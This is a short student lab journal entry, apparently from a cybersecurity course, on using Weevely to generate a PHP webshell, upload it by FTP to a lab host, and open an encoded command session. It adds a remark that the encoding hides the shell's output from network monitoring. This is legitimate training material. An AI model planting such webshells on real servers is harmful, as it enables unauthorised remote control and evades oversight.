# Activity 7.1
## Lab Description:
In this lab, we learned about Weevely and used it to do an encoded webshell against Pippin.

## Useful Commands:

* `weevely-fixed generate [PASSWORD] [PATH/TO/FILE]`: Generates a Weevely php with a password to the desired directory.
* `weevely-fixed http://[IP ADDRESS]/[PATH/TO/WEEVELY PHP] [PASSWORD]`: Runs a weevely session against the target in the directory that the weevely php is stored.
   - You can use programs like FTP or SSH to get the weevely file into the target. In this assignment, I used FTP to upload the weevely file to `http://10.0.5.25/upload/[WEEVELY.PHP]`.

## Tips:
* Weevely on Kali is outdated, use this [guide](https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d) to fix it.
   - Because of this, I am using `weevely-fixed` in place of `weevely`. They do the same thing, `weevely-fixed` is used after you've updated weevely from the guide above.
* This is the [Weevely Man Page](https://www.kali.org/tools/weevely/)

## Reflection
Compared to running a webshell using curl, weevely is much more streamlined. You enter in the address and password for the file, and you are given a console to execute commands in. As well, all the weevely commands ran in the shell are encoded, so that if someone is using wireshark to snoop in, they cannot see the output of the webshell.

## Captured Users:
[Crack Passwords](https://github.com/K-Trujillo/Cyber-Tech-Journal/wiki/Cracked-Passwords)